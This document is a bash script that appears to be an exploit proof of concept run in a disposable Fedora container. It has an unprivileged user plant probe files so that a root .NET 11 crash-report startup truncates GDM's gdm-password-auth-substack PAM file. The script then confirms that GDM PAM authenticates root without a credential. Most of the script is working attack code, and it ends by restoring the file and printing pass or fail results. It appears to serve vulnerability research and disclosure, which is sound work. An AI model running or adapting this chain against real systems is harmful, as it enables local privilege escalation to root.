#!/usr/bin/env bash
# E21 Q26: does an .NET 11 startup probe truncation of GDM's auth-substack wrapper
# turn into a credential-free PAM authentication via pam_gnome_keyring?
# Inert local lab inside a disposable Fedora 45 container on an Aeora public runner.
set -euxo pipefail

OUT=/lab/out/gdm
mkdir -p "$OUT"
exec > >(tee "$OUT/run.log") 2>&1

echo "== host =="
uname -a
cat /etc/fedora-release 2>/dev/null || cat /etc/os-release
id
getenforce 2>/dev/null || true

echo "== dependencies and .NET 11.0.1 =="
dnf -y --setopt=install_weak_deps=False install \
  curl tar gzip python3 libicu openssl-libs krb5-libs zlib ca-certificates \
  passwd util-linux gcc pam-devel dnf-plugins-core rpm cpio "${GDM_PAM_PKG:-gnome-keyring-pam}" >/dev/null
ls -l /usr/lib64/security/pam_gnome_keyring.so /usr/lib64/security/pam_oo7.so /usr/lib64/security/pam_selinux_permit.so /usr/lib64/security/pam_env.so 2>&1 | tee "$OUT/pam-modules.txt" || true
curl -sSL https://dot.net/v1/dotnet-install.sh -o /tmp/dotnet-install.sh
bash /tmp/dotnet-install.sh --channel 11.0 --version 11.0.1 --runtime dotnet --architecture x64 --install-dir /opt/dotnet --no-path | tee "$OUT/install.log"
/opt/dotnet/dotnet --info | tee "$OUT/dotnet-info.txt"
sha256sum /opt/dotnet/shared/Microsoft.NETCore.App/11.0.1/libcoreclr.so | tee "$OUT/libcoreclr.sha256"
gcc -O2 -Wall -o /lab/pamcheck /lab/pamcheck.c -lpam 2>&1 | tee "$OUT/pamcheck-build.txt"

echo "== extract stock GDM PAM files =="
rm -rf /tmp/e21-gdm-rpms /tmp/e21-gdm
mkdir -p /tmp/e21-gdm-rpms /tmp/e21-gdm
dnf -q download --destdir=/tmp/e21-gdm-rpms gdm > "$OUT/gdm-download.txt" 2>&1 || true
for rpm in /tmp/e21-gdm-rpms/gdm-*.rpm; do
  [ -f "$rpm" ] || continue
  rpm2cpio "$rpm" | (cd /tmp/e21-gdm && cpio -idmu --quiet)
done
for pamfile in $(find /tmp/e21-gdm -path '*/pam.d/*' -type f); do
  echo "=== $pamfile ==="
  cat "$pamfile"
done | tee "$OUT/gdm-pam-from-rpm.txt"
# Fedora 45 stock GDM ships these in the vendor PAM directory, with no /etc/pam.d/gdm-password overlay.
test ! -e /etc/pam.d/gdm-password
install -d -m 0755 /usr/lib/pam.d
install -m 0644 /tmp/e21-gdm/usr/lib/pam.d/gdm-password /usr/lib/pam.d/gdm-password
install -m 0644 /tmp/e21-gdm/usr/lib/pam.d/gdm-password-auth-substack /usr/lib/pam.d/gdm-password-auth-substack
rm -f /etc/pam.d/gdm-password /etc/pam.d/gdm-password-auth-substack
ls -l /usr/lib/pam.d/gdm-password /usr/lib/pam.d/gdm-password-auth-substack | tee "$OUT/gdm-pam-installed.txt"
sha256sum /usr/lib/pam.d/gdm-password /usr/lib/pam.d/gdm-password-auth-substack | tee "$OUT/gdm-pam.sha256"

echo "== supporting stock PAM files =="
ls -l /etc/pam.d/password-auth /etc/pam.d/postlogin /etc/pam.d/system-auth 2>&1 | tee "$OUT/pam-support.txt" || true
if [ -f /etc/security/sepermit.conf ]; then cat /etc/security/sepermit.conf | tee "$OUT/sepermit.conf"; else echo "sepermit.conf absent" | tee "$OUT/sepermit.conf"; fi

useradd -m -u 1001 -s /bin/bash e21attacker
id e21attacker

run_pamcheck() {
  local label="$1" service="$2" user="$3"
  timeout 20 runuser -u e21attacker -- /lab/pamcheck "$service" "$user" > "$OUT/pam-${label}.txt" 2>&1 || true
  cat "$OUT/pam-${label}.txt"
  local auth acct
  auth="$(awk '/^PAM_AUTHENTICATE / {split($2,a,"="); print a[2]; exit}' "$OUT/pam-${label}.txt")"
  acct="$(awk '/^PAM_ACCT_MGMT / {split($2,a,"="); print a[2]; exit}' "$OUT/pam-${label}.txt")"
  echo "PAMCHECK_${label}_AUTH_RC=${auth:-missing}" | tee -a "$OUT/pam-results.txt"
  echo "PAMCHECK_${label}_ACCT_RC=${acct:-missing}" | tee -a "$OUT/pam-results.txt"
  PAMCHECK_AUTH="${auth:-}"
  PAMCHECK_ACCT="${acct:-}"
}

fail=0
pass() { echo "PASS $*"; }
fails() { echo "FAIL $*"; fail=1; }

echo "== baseline GDM PAM =="
run_pamcheck baseline_root gdm-password root
if [ -n "${PAMCHECK_AUTH:-}" ] && [ "${PAMCHECK_AUTH}" != "0" ]; then pass "baseline gdm-password auth rejected root"; else fails "baseline gdm-password auth unexpectedly succeeded for root"; fi
run_pamcheck baseline_user gdm-password e21attacker

echo "== root .NET 11 startup probe -> truncate gdm-password-auth-substack =="
rm -rf /tmp/e21crash
install -d -o e21attacker -g e21attacker -m 0755 /tmp/e21crash
runuser -u e21attacker -- mkdir -p /tmp/e21crash/.dotnet/crash-reports
before_stat="$(stat -c 'inode=%i size=%s mode=%a owner=%u:%g' /usr/lib/pam.d/gdm-password-auth-substack)"
echo "wrapper_before=$before_stat" | tee "$OUT/wrapper-before.txt"
fallback_start="$(cat /proc/sys/kernel/ns_last_pid)"
runuser -u e21attacker -- python3 /lab/plant_probes.py /usr/lib/pam.d/gdm-password-auth-substack /tmp/e21crash/.dotnet/crash-reports 20000 "$fallback_start" | tee "$OUT/plant.txt"
DOTNET_EnableCrashReport=1 \
DOTNET_DbgEnableMiniDump=0 \
DOTNET_CrashReportRootPath=/tmp/e21crash \
/opt/dotnet/dotnet /lab/app/CrashProbe.dll > "$OUT/victim.log" 2>&1 &
child=$!
for i in $(seq 1 100); do
  if grep -q 'CrashProbe pid=' "$OUT/victim.log" 2>/dev/null; then break; fi
  sleep 0.05
done
vpid="$(sed -n 's/^CrashProbe pid=\([0-9][0-9]*\)$/\1/p' "$OUT/victim.log" | head -1)"
if [ -n "$vpid" ] && [ -r "/proc/$vpid/status" ]; then
  grep '^Uid:' "/proc/$vpid/status" | tee "$OUT/victim.proc-uid.txt" || true
  grep '^Uid:[[:space:]]*0[[:space:]]' "/proc/$vpid/status" >/dev/null && pass "root victim process runs as UID 0" || fails "victim process is not UID 0"
fi
wait "$child" || true
echo "VICTIM_PID=${vpid:-unknown}"
after_stat="$(stat -c 'inode=%i size=%s mode=%a owner=%u:%g' /usr/lib/pam.d/gdm-password-auth-substack)"
echo "wrapper_after=$after_stat" | tee "$OUT/wrapper-after.txt"
before_inode="$(sed -n 's/.*inode=\([0-9][0-9]*\).*/\1/p' "$OUT/wrapper-before.txt")"
after_inode="$(stat -c %i /usr/lib/pam.d/gdm-password-auth-substack)"
if [ "$(stat -c %s /usr/lib/pam.d/gdm-password-auth-substack)" = "0" ] && [ "$before_inode" = "$after_inode" ]; then pass "root victim truncated gdm-password-auth-substack to zero in place"; else fails "gdm wrapper was not truncated in place"; fi

echo "== after wrapper truncation: PAM auth/account for root =="
run_pamcheck after_root gdm-password root
AFTER_AUTH="${PAMCHECK_AUTH:-}"
AFTER_ACCT="${PAMCHECK_ACCT:-}"
if [ "${AFTER_AUTH}" = "0" ]; then pass "gdm-password authenticated root without a credential"; else fails "gdm-password did not authenticate root"; fi
if [ "${AFTER_ACCT}" = "0" ]; then pass "gdm-password account phase accepted root"; else fails "gdm-password account phase denied root"; fi
run_pamcheck after_user gdm-password e21attacker

echo "== restore wrapper and baseline control =="
install -m 0644 /tmp/e21-gdm/usr/lib/pam.d/gdm-password-auth-substack /usr/lib/pam.d/gdm-password-auth-substack
run_pamcheck restored_root gdm-password root
if [ -n "${PAMCHECK_AUTH:-}" ] && [ "${PAMCHECK_AUTH}" != "0" ]; then pass "restored GDM PAM rejects root"; else fails "restored GDM PAM unexpectedly accepts root"; fi

echo "== Summary =="
echo "E21_Q26_GDM_IMAGE=fedora:45"
echo "E21_Q26_GDM_RUNTIME=Microsoft.NETCore.App 11.0.1"
echo "E21_Q26_GDM_PAM_ROOT_AUTH=$([ "${AFTER_AUTH:-}" = "0" ] && echo YES || echo NO)"
echo "E21_Q26_GDM_PAM_ROOT_ACCT=$([ "${AFTER_ACCT:-}" = "0" ] && echo YES || echo NO)"
echo "E21_Q26_GDM_RESULT=$([ "$fail" = 0 ] && echo PASS || echo FAIL)"
exit "$fail"
